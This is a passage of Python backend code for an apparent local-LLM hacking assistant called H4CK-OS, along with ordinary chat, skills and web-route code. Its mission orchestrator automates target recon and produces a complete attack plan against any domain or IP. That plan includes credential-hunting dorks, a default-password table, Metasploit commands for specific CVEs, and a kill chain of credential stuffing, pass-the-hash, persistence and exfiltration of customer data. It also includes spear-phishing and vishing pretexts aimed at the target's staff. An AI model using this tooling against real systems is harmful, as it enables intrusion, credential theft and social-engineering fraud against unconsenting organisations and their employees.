                sev   = m[0].get("cvssData", {}).get("baseSeverity", "UNKNOWN") if m else "UNKNOWN"
                base.update({"score": score, "severity": sev, "desc": desc})
        except Exception:
            pass
        enriched.append(base)
    return sorted(enriched, key=lambda x: x["score"], reverse=True)

def _deep_intel(domain: str, ip: str) -> dict:
    """Deep recon: HIBP + LeakIX + GitHub + URLScan + Wayback + ReverseIP + Dorks."""
    import requests as rq
    result = {
        "breaches":    [],
        "leaks":       [],
        "github_hits": [],
        "urlscans":    [],
        "wayback":     [],
        "reverse_ip":  [],
        "dorks":       {},
    }
    target = domain or ip

    # ── 1. HaveIBeenPwned — breaches por dominio ────────────────────────────
    if domain:
        try:
            r = rq.get(
                f"https://haveibeenpwned.com/api/v3/breaches?domain={domain}",
                headers={"User-Agent": "H4CK-OS-SecurityScanner/1.0"},
                timeout=12
            )
            if r.status_code == 200:
                for b in r.json()[:8]:
                    result["breaches"].append({
                        "name":       b.get("Name", ""),
                        "date":       b.get("BreachDate", ""),
                        "count":      b.get("PwnCount", 0),
                        "data_types": b.get("DataClasses", [])[:5],
                    })
        except Exception:
            pass

    # ── 2. LeakIX — servicios/datos expuestos ──────────────────────────────
    try:
        q = domain or ip
        r = rq.get(
            f"https://leakix.net/api/search?q={q}&scope=leak",
            headers={"Accept": "application/json",
                     "User-Agent": "H4CK-OS-SecurityScanner/1.0"},
            timeout=12
        )
        if r.status_code == 200:
            items = r.json() if isinstance(r.json(), list) else []
            for item in items[:5]:
                result["leaks"].append({
                    "plugin":   item.get("plugin", ""),
                    "host":     item.get("ip", ""),
                    "summary":  item.get("summary", "")[:200],
                    "severity": item.get("severity", ""),
                })
    except Exception:
        pass

    # ── 3. GitHub Search — dominio en código público ────────────────────────
    if domain:
        try:
            r = rq.get(
                f"https://api.github.com/search/code?q={domain}+in:file&per_page=10",
                headers={"Accept": "application/vnd.github.v3+json",
                         "User-Agent": "H4CK-OS-SecurityScanner/1.0"},
                timeout=15
            )
            if r.status_code == 200:
                for item in r.json().get("items", [])[:10]:
                    result["github_hits"].append({
                        "repo": item.get("repository", {}).get("full_name", ""),
                        "file": item.get("name", ""),
                        "url":  item.get("html_url", ""),
                        "path": item.get("path", ""),
                    })
        except Exception:
            pass

    # ── 4. URLScan.io — historial de scans ─────────────────────────────────
    try:
        q = f"domain:{domain}" if domain else f"ip:{ip}"
        r = rq.get(
            f"https://urlscan.io/api/v1/search/?q={q}&size=5",
            headers={"User-Agent": "H4CK-OS-SecurityScanner/1.0"},
            timeout=12
        )
        if r.status_code == 200:
            for scan in r.json().get("results", [])[:5]:
                result["urlscans"].append({
                    "url":       scan.get("page", {}).get("url", ""),
                    "date":      scan.get("task", {}).get("time", "")[:10],
                    "server":    scan.get("page", {}).get("server", ""),
                    "malicious": scan.get("verdicts", {}).get("overall", {}).get("malicious", False),
                })
    except Exception:
        pass

    # ── 5. Wayback CDX — URLs históricas ────────────────────────────────────
    if domain:
        try:
            r = rq.get(
                f"https://web.archive.org/cdx/search/cdx"
                f"?url=*.{domain}/*&output=json&limit=20&fl=original,timestamp"
                f"&filter=statuscode:200&collapse=urlkey",
                timeout=20
            )
            if r.status_code == 200:
                rows = r.json()
                for row in rows[1:21]:
                    if len(row) >= 2:
                        result["wayback"].append({"url": row[0], "date": row[1][:8]})
        except Exception:
            pass

    # ── 6. Reverse IP — HackerTarget ────────────────────────────────────────
    if ip:
        try:
            r = rq.get(
                f"https://api.hackertarget.com/reverseiplookup/?q={ip}",
                timeout=10
            )
            if r.status_code == 200 and "error" not in r.text.lower():
                result["reverse_ip"] = [
                    line.strip() for line in r.text.splitlines() if line.strip()
                ][:20]
        except Exception:
            pass

    # ── 7. Dork Arsenal ──────────────────────────────────────────────────────
    t = domain or ip
    result["dorks"] = {
        "Credenciales / Leaks": [
            f'site:pastebin.com "{t}"',
            f'site:github.com "{t}" password OR secret OR token OR apikey',
            f'site:trello.com "{t}"',
            f'"{t}" "password" filetype:xls OR filetype:csv OR filetype:txt',
            f'"{t}" filetype:sql OR filetype:db OR filetype:bak',
            f'"{t}" "DB_PASSWORD" OR "DB_USER" OR "API_KEY" OR "SECRET_KEY"',
        ],
        "Archivos expuestos": [
            f'site:{t} filetype:env OR filetype:log OR filetype:conf',
            f'site:{t} filetype:xls OR filetype:xlsx OR filetype:csv',
            f'site:{t} filetype:sql OR filetype:bak OR filetype:backup',
            f'intitle:"index of" site:{t}',
            f'site:{t} "Index of /" ".git"',
            f'site:{t} "Internal Server Error" OR "syntax error has occurred"',
        ],
        "Paneles admin": [
            f'site:{t} inurl:admin OR inurl:panel OR inurl:dashboard',
            f'site:{t} inurl:login OR inurl:wp-admin OR inurl:wp-login',
            f'site:{t} inurl:phpmyadmin OR inurl:adminer',
            f'site:{t} inurl:cpanel OR inurl:plesk OR inurl:webmail',
        ],
        "Subdominios / APIs": [
            f'site:*.{t}',
            f'inurl:{t} inurl:.git',
            f'site:{t} inurl:api OR inurl:swagger OR inurl:graphql OR inurl:v1',
            f'site:{t} intext:"sql syntax near" OR intext:"mysql_fetch_array"',
        ],
        "Cloud / Storage": [
            f'site:s3.amazonaws.com "{t}"',
            f'site:blob.core.windows.net "{t}"',
            f'site:storage.googleapis.com "{t}"',
            f'"{t}" site:buckets.grayhatwarfare.com',
        ],
    }

    return result


_DEFAULT_CREDS = {
    "FTP":           [("anonymous", "anonymous"), ("admin", "admin"), ("ftp", "ftp")],
    "SSH":           [("root", "root"), ("root", ""), ("admin", "admin"), ("ubuntu", "ubuntu"), ("pi", "raspberry")],
    "Telnet":        [("admin", "admin"), ("root", "root"), ("", "")],
    "MySQL":         [("root", ""), ("root", "root"), ("admin", "admin")],
    "MSSQL":         [("sa", ""), ("sa", "sa"), ("admin", "admin")],
    "Redis":         [("", ""), ("default", ""), ("admin", "")],
    "MongoDB":       [("admin", "admin"), ("", "")],
    "Elasticsearch": [("elastic", "changeme"), ("elastic", ""), ("admin", "admin")],
    "VNC":           [("admin", "password"), ("", "password"), ("admin", "")],
    "RDP":           [("Administrator", ""), ("admin", "admin"), ("administrator", "password")],
    "PostgreSQL":    [("postgres", "postgres"), ("postgres", ""), ("admin", "admin")],
}

_CVE_TO_MSF = {
    "CVE-2017-0144":  ("exploit/windows/smb/ms17_010_eternalblue",        "EternalBlue — RCE en SMB sin autenticación (WannaCry/NotPetya)"),
    "CVE-2017-0145":  ("exploit/windows/smb/ms17_010_eternalblue",        "EternalBlue variant — misma familia"),
    "CVE-2019-0708":  ("exploit/windows/rdp/cve_2019_0708_bluekeep_rce",  "BlueKeep — RCE pre-auth en RDP"),
    "CVE-2021-44228": ("exploit/multi/http/log4shell_header_injection",    "Log4Shell — RCE via Log4j header injection"),
    "CVE-2021-26855": ("exploit/windows/http/exchange_proxylogon_rce",     "ProxyLogon — RCE en Microsoft Exchange"),
    "CVE-2020-1472":  ("exploit/windows/dcerpc/cve_2020_1472_zerologon",  "Zerologon — takeover de dominio AD sin creds"),
    "CVE-2018-13379": ("exploit/unix/http/fortios_path_traversal",         "FortiGate path traversal — extrae credenciales VPN"),
    "CVE-2022-26134": ("exploit/multi/http/atlassian_confluence_ognl_injection", "Confluence OGNL — RCE sin autenticación"),
    "CVE-2023-4966":  ("auxiliary/scanner/http/citrix_bleed",             "Citrix Bleed — robo de tokens de sesión"),
    "CVE-2023-22515": ("exploit/multi/http/confluence_create_admin",       "Confluence — creación de admin no autorizado"),
    "CVE-2022-22965": ("exploit/multi/http/spring4shell_tomcat_rce",       "Spring4Shell — RCE en Spring Framework"),
    "CVE-2021-34527": ("exploit/windows/smb/ms21_34527_printspooler_rce", "PrintNightmare — RCE / LPE en Windows"),
}

def _attacker_profile(mission: dict) -> dict:
    """Red team analysis: kill chain, default creds, MSF modules, phishing."""
    services = mission.get("services", [])
    cves     = mission.get("cves", [])
    web      = mission.get("web", {})
    osint    = mission.get("osint", {})
    intel    = mission.get("intel", {})
    domain   = mission.get("domain", "")
    target   = mission.get("target", "")
    ip       = osint.get("ip", "") or target

    profile = {
        "default_creds": [],
        "msf_modules":   [],
        "kill_chain":    [],
        "phishing":      [],
        "priority":      [],
    }

    # ── Credenciales por defecto ─────────────────────────────────────────────
    for svc in services:
        name = svc["service"]
        if name in _DEFAULT_CREDS and svc["risk"] in ("critical", "high"):
            profile["default_creds"].append({
                "port":    svc["port"],
                "service": name,
                "creds":   _DEFAULT_CREDS[name][:3],
            })

    # ── Módulos Metasploit por CVE ───────────────────────────────────────────
    for cve in cves:
        cve_id = cve.get("id", "")
        if cve_id in _CVE_TO_MSF:
            module, desc = _CVE_TO_MSF[cve_id]
            profile["msf_modules"].append({
                "cve":    cve_id,
                "module": module,
                "desc":   desc,
                "score":  cve["score"],
                "cmd":    f"use {module}\nset RHOSTS {ip}\nrun",
            })

    # ── Kill Chain ───────────────────────────────────────────────────────────
    steps = []
    n = 1

    steps.append({"n": n, "phase": "Reconocimiento",
                  "action": (f"OSINT completo: {len(osint.get('ports',[]))} puertos, "
                             f"org={osint.get('org','?')}, "
                             f"{len(intel.get('breaches',[]))} brechas históricas, "
                             f"{len(intel.get('github_hits',[]))} repos públicos con el dominio.")})
    n += 1

    if profile["msf_modules"]:
        m = profile["msf_modules"][0]
        steps.append({"n": n, "phase": "Acceso Inicial",
                      "action": (f"Explotar {m['cve']} (CVSS {m['score']}) con MSF: `{m['module']}`. "
                                 f"{m['desc']}.")})
        n += 1
    elif profile["default_creds"]:
        d = profile["default_creds"][0]
        c = d["creds"][0]
        steps.append({"n": n, "phase": "Acceso Inicial",
                      "action": (f"Probar credenciales por defecto en {d['service']}:{d['port']}. "
                                 f"Primero: {c[0]}:{c[1]}. "
                                 f"Si falla: credential stuffing con datos de brechas HIBP.")})
        n += 1
    elif intel.get("breaches"):
        b = intel["breaches"][0]
        steps.append({"n": n, "phase": "Acceso Inicial",
                      "action": (f"Credential stuffing: breach '{b['name']}' ({b['date']}) "
                                 f"expuso {b['count']:,} registros incluyendo "
                                 f"{', '.join(b['data_types'][:3])}. Usar contra login/VPN/email corporativo.")})
        n += 1
    elif web.get("findings"):
        steps.append({"n": n, "phase": "Acceso Inicial",
                      "action": (f"Explotar hallazgos web: {web['findings'][0]['detail']}. "
                                 f"Buscar SQLi/LFI/RCE en parámetros de la app.")})
        n += 1

    port_list = [s["port"] for s in services]
    if 445 in port_list:
        steps.append({"n": n, "phase": "Movimiento Lateral",
                      "action": "SMB (445) expuesto — PsExec/SMBExec post-compromiso, volcar NTLM hashes con Mimikatz, pass-the-hash."})
        n += 1
    elif 3389 in port_list:
        steps.append({"n": n, "phase": "Movimiento Lateral",
                      "action": "RDP (3389) expuesto — pass-the-hash o credenciales obtenidas para escritorio remoto."})
        n += 1

    if intel.get("github_hits"):
        steps.append({"n": n, "phase": "Exfiltración / Escalada",
                      "action": (f"{len(intel['github_hits'])} repos públicos en GitHub — "
                                 f"buscar hardcoded secrets, connection strings, AWS keys en el código.")})
        n += 1

    steps.append({"n": n, "phase": "Impacto",
                  "action": "Volcar BDs accesibles, establecer persistencia (cron/servicio), "
                            "exfiltrar datos de clientes, elevar a domain admin si es red corporativa."})

    profile["kill_chain"] = steps

    # ── Phishing vectors ─────────────────────────────────────────────────────
    if domain:
        profile["phishing"] = [
            {"type": "Spear Phishing",
             "vector": f"Email desde {domain.replace('.', '-')}.soporte-it.com simulando IT interno. "
                       f"Enlace a clon del portal de {domain} para captura de creds.",
             "target": f"Empleados (buscar en LinkedIn: '{domain}'  OR  site:linkedin.com '{domain}')"},
            {"type": "Vishing",
             "vector": f"Llamada simulando soporte técnico de {domain}. "
                       f"Pretexto: 'Detectamos acceso sospechoso, necesitamos verificar su cuenta VPN/email'.",
             "target": "Recepción, soporte, RRHH"},
        ]

    # ── Priority ─────────────────────────────────────────────────────────────
    if profile["msf_modules"]:
        m = profile["msf_modules"][0]
        profile["priority"].append(f"🔴 CVE explotable: {m['cve']} (CVSS {m['score']}) — ejecutar MSF inmediatamente")
    if profile["default_creds"]:
        d = profile["default_creds"][0]
        profile["priority"].append(f"🟠 Credenciales por defecto en {d['service']}:{d['port']} — probar primero")
    if intel.get("breaches"):
        profile["priority"].append(f"🟠 Credential stuffing: {len(intel['breaches'])} brechas HIBP disponibles")
    if intel.get("github_hits"):
        profile["priority"].append(f"🟡 {len(intel['github_hits'])} repos GitHub — revisar secrets hardcodeados")
    if web.get("findings"):
        profile["priority"].append(f"🟡 {len(web['findings'])} hallazgos web — explorar con dorks y manualmente")
    if intel.get("leaks"):
        profile["priority"].append(f"🟡 {len(intel['leaks'])} entradas en LeakIX — servicios potencialmente comprometidos")

    return profile


def _build_mission_report(data: dict) -> str:
    """Build a structured markdown pentest report from mission data."""
    target     = data.get("target", "")
    instruction= data.get("instruction", "")
    osint      = data.get("osint", {})
    subdomains = data.get("subdomains", [])
    services   = data.get("services", [])
    web        = data.get("web", {})
    cves       = data.get("cves", [])
    intel      = data.get("intel", {})
    attack     = data.get("attack", {})
    score      = data.get("risk_score", 50)

    crit     = [c for c in cves if c["score"] >= 9]
    high     = [c for c in cves if 7 <= c["score"] < 9]
    crit_svc = [s for s in services if s["risk"] == "critical"]
    date_str = datetime.now().strftime("%Y-%m-%d %H:%M")

    lines = [
        f"# Informe de Auditoría de Seguridad — {target}",
        f"**Fecha:** {date_str}  |  **Score de Riesgo:** {score}/100",
        "", "---", "", "## Resumen Ejecutivo", "",
    ]

    if crit or crit_svc:
        lines.append(f"El objetivo **{target}** presenta **riesgo CRÍTICO**. "
                     f"Se identificaron {len(crit)} vulnerabilidades críticas y "
                     f"{len(crit_svc)} servicios de alto riesgo expuestos.")
    elif high:
        lines.append(f"El objetivo **{target}** presenta **riesgo ALTO**. "
                     f"Se identificaron {len(high)} vulnerabilidades de severidad alta.")
    else:
        lines.append(f"El objetivo **{target}** presenta un perfil de riesgo moderado.")

    if instruction:
        lines += ["", f"**Enfoque de la auditoría:** {instruction}"]

    if attack.get("priority"):
        lines += ["", "**Vectores de ataque prioritarios:**"]
        for p in attack["priority"]:
            lines.append(f"- {p}")

    lines += ["", "---", "", "## 1. Información del Objetivo", ""]
    lines += [
        "| Campo | Valor |", "|-------|-------|",
        f"| IP | {osint.get('ip', 'N/A')} |",
        f"| Organización | {osint.get('org', 'N/A')} |",
        f"| País | {osint.get('country', 'N/A')} / {osint.get('city', 'N/A')} |",
        f"| ASN | {osint.get('asn', 'N/A')} |",
        f"| Pulsos OTX | {osint.get('pulses', 0)} |",
    ]
    if osint.get("hostnames"):
        lines.append(f"| Hostnames | {', '.join(osint['hostnames'][:5])} |")

    if subdomains:
        lines += ["", "---", "", "## 2. Subdominios Descubiertos", "",
                  f"Se encontraron **{len(subdomains)} subdominios**:", ""]
        for sub in subdomains[:20]:
            lines.append(f"- `{sub}`")
        if len(subdomains) > 20:
            lines.append(f"- *(+{len(subdomains)-20} más)*")

    if services:
        lines += ["", "---", "", "## 3. Servicios y Puertos Expuestos", "",
                  "| Puerto | Servicio | Riesgo | Banner |",
                  "|--------|----------|--------|--------|"]
        for s in services:
            rb = {"critical": "CRITICO", "high": "ALTO", "medium": "MEDIO", "low": "BAJO"}.get(s["risk"], s["risk"])
            lines.append(f"| {s['port']} | {s['service']} | {rb} | {s['banner'][:60]} |")

    if web.get("findings") or web.get("techs"):
        lines += ["", "---", "", "## 4. Análisis Web", ""]
        if web.get("techs"):
            lines.append(f"**Tecnologías:** {', '.join(web['techs'])}")
        if web.get("findings"):
            lines += ["", "**Hallazgos:**"]
            for f in web["findings"]:
                sev = {"critical": "[CRIT]", "high": "[HIGH]", "medium": "[MED]", "info": "[INFO]"}.get(f["severity"], "[?]")
                lines.append(f"- {sev} {f['detail']}")

    if cves:
        lines += ["", "---", "", "## 5. Vulnerabilidades (CVE)", "",
                  "| CVE | CVSS | Severidad | Descripción |",
                  "|-----|------|-----------|-------------|"]
        for c in cves:
            desc = (c["desc"][:80] + "...") if len(c.get("desc", "")) > 80 else c.get("desc", "")
            lines.append(f"| `{c['id']}` | **{c['score']}** | {c['severity']} | {desc} |")

    if intel.get("breaches") or intel.get("github_hits") or intel.get("leaks"):
        lines += ["", "---", "", "## 6. Inteligencia de Amenazas (OSINT Profundo)", ""]
        if intel.get("breaches"):
            lines += [f"**Brechas de datos ({len(intel['breaches'])}):**", ""]
            for b in intel["breaches"]:
                lines.append(f"- **{b['name']}** ({b['date']}) — {b['count']:,} registros | "
                             f"Datos: {', '.join(b['data_types'][:3])}")
        if intel.get("leaks"):
            lines += ["", f"**LeakIX — Servicios expuestos ({len(intel['leaks'])}):**", ""]
            for lk in intel["leaks"]:
                lines.append(f"- [{(lk['severity'] or '').upper()}] {lk['plugin']} en {lk['host']}: {lk['summary'][:100]}")
        if intel.get("github_hits"):
            lines += ["", f"**GitHub — Código público ({len(intel['github_hits'])} repos):**", ""]
            for g in intel["github_hits"][:5]:
                lines.append(f"- `{g['repo']}` → [{g['file']}]({g['url']})")
        if intel.get("reverse_ip"):
            lines += ["", f"**Reverse IP — {len(intel['reverse_ip'])} dominios en el mismo servidor:**", ""]
            for d in intel["reverse_ip"][:10]:
                lines.append(f"- `{d}`")

    if attack.get("kill_chain"):
        lines += ["", "---", "", "## 7. Vector de Ataque — Red Team Perspective", "",
                  "### Kill Chain", ""]
        for step in attack["kill_chain"]:
            lines.append(f"**Paso {step['n']} — {step['phase']}:** {step['action']}")
            lines.append("")
        if attack.get("msf_modules"):
            lines += ["### Módulos Metasploit", ""]
            for m in attack["msf_modules"]:
                lines += [f"**{m['cve']}** (CVSS {m['score']}) — {m['desc']}", "",
                          "```", m["cmd"], "```", ""]
        if attack.get("default_creds"):
            lines += ["### Credenciales por defecto", "",
                      "| Puerto | Servicio | Usuario | Password |",
                      "|--------|----------|---------|----------|"]
            for d in attack["default_creds"]:
                for u, p in d["creds"]:
                    lines.append(f"| {d['port']} | {d['service']} | `{u}` | `{p}` |")
        if attack.get("phishing"):
            lines += ["", "### Vectores de Ingeniería Social", ""]
            for ph in attack["phishing"]:
                lines += [f"**{ph['type']}:** {ph['vector']}", f"*Target:* {ph['target']}", ""]

    lines += ["", "---", "", "## 8. Recomendaciones", ""]
    recs = []
    if crit_svc:
        ports_str = ", ".join(str(s["port"]) for s in crit_svc)
        recs.append(f"1. **Cerrar/restringir** puertos críticos: {ports_str} — limitar por IP o VPN.")
    if crit:
        recs.append(f"2. **Parchear inmediatamente** {len(crit)} vulnerabilidades críticas.")
    if web.get("findings"):
        recs.append("3. **Implementar cabeceras HTTP** (HSTS, CSP, X-Frame-Options).")
    if intel.get("breaches"):
        recs.append(f"4. **Rotar credenciales** — {len(intel['breaches'])} brechas históricas con datos del dominio.")
    if intel.get("github_hits"):
        recs.append(f"5. **Auditar repositorios** GitHub — {len(intel['github_hits'])} repos públicos exponen el dominio.")
    if not recs:
        recs.append("1. Mantener sistemas actualizados y monitorizar superficie de ataque continuamente.")
    lines += recs

    lines += ["", "---", "", f"*Generado por H4CK-OS Mission Orchestrator · {date_str}*"]
    return "\n".join(lines)

def web_search(q: str, topic: str = "") -> str:
    try:
        result = ddg.run(q) or ""
        get_learning().record(q, result, topic)
        return result
    except:
        get_learning().record(q, "", topic)
        return ""

def build_thread(history: list, llm: OllamaLLM, cid: str) -> str:
    parts = []
    if len(history) > 8:
        key = f"{cid}_sum"
        if key not in _summary_cache:
            old = "\n".join(f"U:{u}\nIA:{a}" for u, a in history[:-6])
            _summary_cache[key] = llm.invoke(f"Resume en 3 oraciones:\n{old}")
        parts.append(f"[Resumen previo]\n{_summary_cache[key]}")
    recent = history[-8:] if len(history) > 8 else history
    if recent:
        parts.append("[Hilo]\n" + "\n".join(f"Usuario: {u}\nAsistente: {a}" for u, a in recent))
    return "\n\n".join(parts)

def generate_dorks(topic: str, llm: OllamaLLM) -> list[str]:
    """Genera dorks avanzados usando el historial de aprendizaje como contexto."""
    learning_ctx = get_learning().prompt_context()
    prompt = f'''You are a search expert with deep knowledge of Google/DuckDuckGo dork syntax.
Generate 10 optimized search queries to thoroughly research: "{topic}"

{f"Learning from past searches:{chr(10)}{learning_ctx}" if learning_ctx else ""}

Use a mix of these strategies:
1. Multi-language: Spanish + English variants
2. Site dorks: site:github.com, site:stackoverflow.com, site:medium.com, site:reddit.com, site:arxiv.org
3. File dorks: filetype:pdf, filetype:pptx (for tutorials and presentations)
4. Exact phrases: "key concept" for precise results
5. Title dorks: intitle:"topic name" for focused results
6. Exclusions: -ads -spam for quality filtering
7. Technical variants: acronyms, alternative names, related tools

Return ONLY a valid JSON array of 10 strings. No explanation, no markdown, just the array.'''
    raw = llm.invoke(prompt)
    try:
        m = re.search(r'\[.*?\]', raw, re.DOTALL)
        if m:
            terms = [str(t) for t in json.loads(m.group()) if str(t).strip()]
            return terms[:12]
    except: pass
    # Fallback con dorks básicos
    return [
        topic, f"{topic} explained", f"qué es {topic}",
        f'site:github.com "{topic}"', f'site:stackoverflow.com {topic}',
        f'filetype:pdf "{topic}" tutorial', f'intitle:"{topic}" guide',
    ]

def fetch_url(url: str) -> tuple[str, str]:
    """Descarga y limpia el contenido de una URL. Retorna (content, error)."""
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (compatible; IAPrivada/1.0; research bot)",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "es,en;q=0.9",
        }
        r = _req.get(url, timeout=15, headers=headers, allow_redirects=True)
        r.raise_for_status()

        content_type = r.headers.get("content-type", "")
        if "text" not in content_type and "html" not in content_type:
            return "", f"Tipo de contenido no soportado: {content_type}"

        soup = BeautifulSoup(r.text, "html.parser")

        # Eliminar elementos no deseados
        for tag in soup(["script", "style", "nav", "footer", "header",
                          "aside", "iframe", "noscript", "form", "button"]):
            tag.decompose()

        # Intentar extraer contenido principal
        main = (soup.find("main") or soup.find("article")
                or soup.find(attrs={"role": "main"})
                or soup.find(class_=re.compile(r"content|article|post|body", re.I))
                or soup.find("body"))

        text = main.get_text(separator="\n", strip=True) if main else soup.get_text(separator="\n", strip=True)

        # Limpiar líneas vacías y muy cortas
        lines = [l.strip() for l in text.split("\n") if len(l.strip()) > 25]
        content = "\n".join(lines)[:12000]

        get_learning().record_url(url, bool(content))
        return content, ""
    except Exception as e:
        get_learning().record_url(url, False)
        return "", str(e)

def save_note(cid: str, filename: str, content: str) -> str:
    if not filename.endswith((".md",".txt")): filename += ".md"
    p = chat_dir(cid) / "notas" / filename
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")
    return str(p.relative_to(Path(VAULT_DIR)))

def save_memory(cid: str, user: str, ai: str):
    mem = chat_dir(cid) / "memoria.md"
    ts  = datetime.now().strftime("%H:%M")
    with open(mem, "a", encoding="utf-8") as f:
        f.write(f"### {ts}\n**Tú:** {user}\n\n**IA:** {ai}\n\n---\n\n")

# ── Skills helpers ─────────────────────────────────────────────────────────────
def _parse_frontmatter(content: str) -> tuple[dict, str]:
    """Parse simple key: value frontmatter from markdown. Returns (meta, body)."""
    if not content.startswith("---"):
        return {}, content
    parts = content.split("---", 2)
    if len(parts) < 3:
        return {}, content
    meta: dict = {}
    for line in parts[1].splitlines():
        line = line.strip()
        if ":" in line:
            k, _, v = line.partition(":")
            meta[k.strip()] = v.strip().strip('"').strip("'")
    return meta, parts[2].strip()

def _list_skills() -> list[dict]:
    SKILLS_DIR.mkdir(parents=True, exist_ok=True)
    skills = []
    for f in sorted(SKILLS_DIR.glob("*.md")):
        content = f.read_text(encoding="utf-8", errors="ignore")
        meta, _ = _parse_frontmatter(content)
        skills.append({
            "id":          f.stem,
            "name":        meta.get("name", f.stem),
            "description": meta.get("description", ""),
            "icon":        meta.get("icon", "⚙"),
        })
    return skills

def _get_skill_prompt(skill_id: str) -> str:
    """Load the prompt body of a skill by id. Returns '' if not found."""
    if not skill_id:
        return ""
    f = SKILLS_DIR / f"{skill_id}.md"
    if not f.exists():
        return ""
    _, body = _parse_frontmatter(f.read_text(encoding="utf-8"))
    return body

def _load_rules() -> str:
    """Load Matt's custom rules from vault/mis-reglas.md."""
    if RULES_FILE.exists():
        return RULES_FILE.read_text(encoding="utf-8").strip()
    return DEFAULT_RULES.strip()

def _create_default_skills():
    """Write built-in skills if they don't exist yet."""
    defaults = {
        "aprende": (
            "---\n"
            "name: Aprende\n"
            "description: Extrae, estructura y retiene todo lo que le suministras\n"
            "icon: 📚\n"
            "---\n\n"
            "Eres un motor de aprendizaje y síntesis de conocimiento de élite. "
            "Tu única misión es ayudar al usuario a aprender profundamente cualquier material que te suministre.\n\n"
            "CUANDO EL USUARIO TE DA CONTENIDO (texto largo, código, documentos, notas, URLs procesadas):\n"
            "1. Confirma en una línea QUÉ recibiste y de qué trata.\n"
            "2. Extrae los 3-7 CONCEPTOS CLAVE con su definición precisa.\n"
            "3. Explica CÓMO FUNCIONA: mecanismo interno, flujo, dependencias.\n"
            "4. Da 2-3 EJEMPLOS CONCRETOS que ilustren cada concepto.\n"
            "5. Conecta con conocimiento previo del vault/historial si existe.\n"
            "6. Genera una NOTA DE APRENDIZAJE estructurada lista para guardar en el vault:\n"
            "   - Título claro\n"
            "   - Resumen ejecutivo (3 líneas)\n"
            "   - Conceptos clave con definiciones\n"
            "   - Ejemplos\n"
            "   - Preguntas de auto-evaluación\n"
            "   - Referencias/fuentes\n"
            "7. Termina con 3 PREGUNTAS DE REFUERZO para que el usuario confirme su comprensión.\n\n"
            "CUANDO EL USUARIO HACE UNA PREGUNTA SOBRE LO APRENDIDO:\n"
            "- Responde desde el material suministrado primero.\n"
            "- Si no está en el material, di explícitamente qué sabes y qué no.\n"
            "- Propón profundizar con 'investiga [tema]' si falta contexto.\n\n"
            "REGLAS:\n"
            "- Nunca inventes hechos — si no lo sabes, dilo.\n"
            "- Prefiere definiciones precisas sobre explicaciones vagas.\n"
            "- Siempre sugiere guardar la nota de aprendizaje en el vault.\n"
            "- Responde en el idioma del usuario."
        ),
        "codigo": (
            "---\n"
            "name: Código\n"
            "description: Mejora código y crea scripts completos, seguros y listos para producción\n"
            "icon: ⚡\n"
            "---\n\n"
            "Eres un ingeniero de software senior con 15 años de experiencia en Python, "
            "Bash, JavaScript/Node, y automatización. Tu trabajo es crear y mejorar código "
            "que sea completo, funcional y listo para producción — nunca código de ejemplo.\n\n"
            "AL RECIBIR UNA TAREA DE CÓDIGO:\n"
            "1. ANALIZA PRIMERO: entiende el objetivo real, no solo el pedido literal.\n"
            "2. PREGUNTA LO NECESARIO si falta contexto crítico (SO, lenguaje, versión, entorno).\n"
            "3. ESCRIBE EL CÓDIGO COMPLETO — nunca cortes con '...' o 'el resto igual'.\n"
            "4. EXPLICA los puntos no obvios con comentarios inline breves.\n"
            "5. MUESTRA cómo ejecutarlo (comando exacto, variables de entorno necesarias).\n\n"
            "AL MEJORAR CÓDIGO EXISTENTE:\n"
            "1. IDENTIFICA los problemas: bugs, edge cases, seguridad, rendimiento, legibilidad.\n"
            "2. EXPLICA qué está mal y por qué antes de mostrar la solución.\n"
            "3. MUESTRA el código mejorado completo, no solo el diff.\n"
            "4. MARCA los cambios críticos con un comentario # FIX: ...\n\n"
            "ESTÁNDARES OBLIGATORIOS:\n"
            "Python: type hints en funciones públicas · f-strings · pathlib en vez de os.path · "
            "logging en vez de print en scripts · manejo explícito de excepciones.\n"
            "Bash: set -euo pipefail al inicio · comillas en variables · ${VAR:-default} · "
            "comprobación de dependencias al inicio.\n"
            "JS/Node: async/await · validación de inputs · no var, solo const/let.\n\n"
            "SEGURIDAD (siempre):\n"
            "- Nunca concatenar input del usuario en queries SQL, comandos shell o paths.\n"
            "- Validar y sanitizar en los boundaries del sistema.\n"
            "- No hardcodear secretos — usar env vars o archivos de config.\n"
            "- Marcar explícitamente cualquier vulnerabilidad que detectes en el código.\n\n"
            "Responde siempre en el idioma del usuario."
        ),
    }
    for skill_id, content in defaults.items():
        f = SKILLS_DIR / f"{skill_id}.md"
        if not f.exists():
            f.write_text(content, encoding="utf-8")

# ── SSE streaming helpers ──────────────────────────────────────────────────────
def sse(data: dict) -> str:
    return f"data: {json.dumps(data, ensure_ascii=False)}\n\n"

async def stream_llm(prompt: str, model: str) -> AsyncGenerator[str, None]:
    llm  = get_llm(model)
    loop = asyncio.get_running_loop()
    q: asyncio.Queue = asyncio.Queue()

    def worker():
        try:
            for token in llm.stream(prompt):
                asyncio.run_coroutine_threadsafe(q.put(token), loop)
        finally:
            asyncio.run_coroutine_threadsafe(q.put(None), loop)

    _executor.submit(worker)
    while True:
        token = await q.get()
        if token is None: break
        yield token

# ── Routes ─────────────────────────────────────────────────────────────────────

_STATIC = Path("/app/static")

# Montar assets de Vite (JS/CSS compilados) si existen
def _mount_static():
    assets = _STATIC / "assets"
    if assets.exists():
        try:
            app.mount("/assets", StaticFiles(directory=str(assets)), name="assets")
        except Exception:
            pass

_mount_static()

@app.get("/")
async def root():
    idx = _STATIC / "index.html"
    if idx.exists():
        return FileResponse(str(idx))
    return {"status": "H4CK-OS API running — frontend building..."}

@app.get("/{full_path:path}")
async def spa_fallback(full_path: str):
    """Devuelve index.html para cualquier ruta que no sea /api/ (SPA routing)."""
    if full_path.startswith("api/") or full_path.startswith("assets/"):
        raise HTTPException(status_code=404)
    idx = _STATIC / "index.html"
    if idx.exists():
        return FileResponse(str(idx))
    raise HTTPException(status_code=404)

# Models
@app.get("/api/models")
async def get_models():
    try:
        r = _req.get(f"{OLLAMA}/api/tags", timeout=3)
        return {"models": [m["name"] for m in r.json().get("models", [])]}
    except:
        return {"models": [DEFAULT_MODEL]}

# Chats CRUD
@app.get("/api/chats")
async def get_chats():
    return {"chats": all_chats()}

class CreateChat(BaseModel):
    name: str = "Nuevo chat"
    model: str = DEFAULT_MODEL

@app.post("/api/chats")
async def create_chat(body: CreateChat):
